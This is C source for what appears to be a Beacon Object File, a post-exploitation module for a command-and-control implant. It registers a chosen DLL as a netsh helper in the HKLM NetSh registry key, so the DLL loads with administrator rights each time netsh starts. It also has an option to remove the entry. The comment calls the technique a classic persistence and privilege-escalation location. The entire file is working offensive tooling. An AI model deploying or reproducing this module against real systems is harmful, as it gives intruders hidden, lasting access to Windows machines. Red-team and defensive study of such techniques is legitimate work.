/*
 * bof-netshpersistence <dll> [value-name] [remove]
 *
 * Register a netsh helper DLL under
 *   HKLM\SOFTWARE\Microsoft\NetSh
 *
 * netsh loads every value in that key as a helper when it starts.  This is a
 * classic persistence/privilege-escalation location; it needs local admin.
 *
 * remove=1 deletes the named value instead of writing it.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

#define NETSHPATH "SOFTWARE\\Microsoft\\NetSh"

void go(char *args, int alen)
{
    datap parser;
    char *dll = NULL, *vname = NULL;
    int dlen = 0, vlen = 0, remove = 0;
    HKEY h;
    LONG rc;
    DWORD disp = 0;

    BeaconDataParse(&parser, args, alen);
    dll = BeaconDataExtract(&parser, &dlen);
    vname = BeaconDataExtract(&parser, &vlen);
    remove = BeaconDataInt(&parser);
    if (!vname || !vname[0]) vname = "bof";

    BeaconPrintf(CALLBACK_OUTPUT, "================ netsh helper persistence ================\n");

    rc = ADVAPI32$RegCreateKeyExA(HKEY_LOCAL_MACHINE, NETSHPATH, 0, NULL,
                                  REG_OPTION_NON_VOLATILE, KEY_SET_VALUE,
                                  NULL, &h, &disp);
    if (rc != ERROR_SUCCESS) {
        bof_error_win32("RegCreateKeyEx(HKLM\\" NETSHPATH ")", rc,
                        "administrator rights are required");
        return;
    }

    if (remove) {
        rc = ADVAPI32$RegDeleteValueA(h, vname);
        if (rc == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] removed value '%s' from %s\n", vname, NETSHPATH);
        } else if (rc == ERROR_FILE_NOT_FOUND) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] value '%s' was not present\n", vname);
        } else {
            bof_error_win32("RegDeleteValue(NetSh)", rc,
                            "the helper value could not be removed");
            bof_error_context("value", vname);
        }
    } else {
        if (!dll || !dll[0]) {
            bof_error_text("netsh helper", "a DLL path is required");
            ADVAPI32$RegCloseKey(h);
            return;
        }
        rc = ADVAPI32$RegSetValueExA(h, vname, 0, REG_SZ,
                                     (const BYTE *)dll, (DWORD)bof_strlen(dll) + 1);
        if (rc == ERROR_SUCCESS) {
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[+] registered netsh helper '%s' -> %s\n", vname, dll);
            BeaconPrintf(CALLBACK_OUTPUT,
                         "[*] the DLL loads the next time netsh starts (admin, high integrity)\n");
        } else {
            bof_error_win32("RegSetValueEx(NetSh)", rc,
                            "the helper value could not be written");
            bof_error_context("value", vname);
        }
    }

    ADVAPI32$RegCloseKey(h);
}
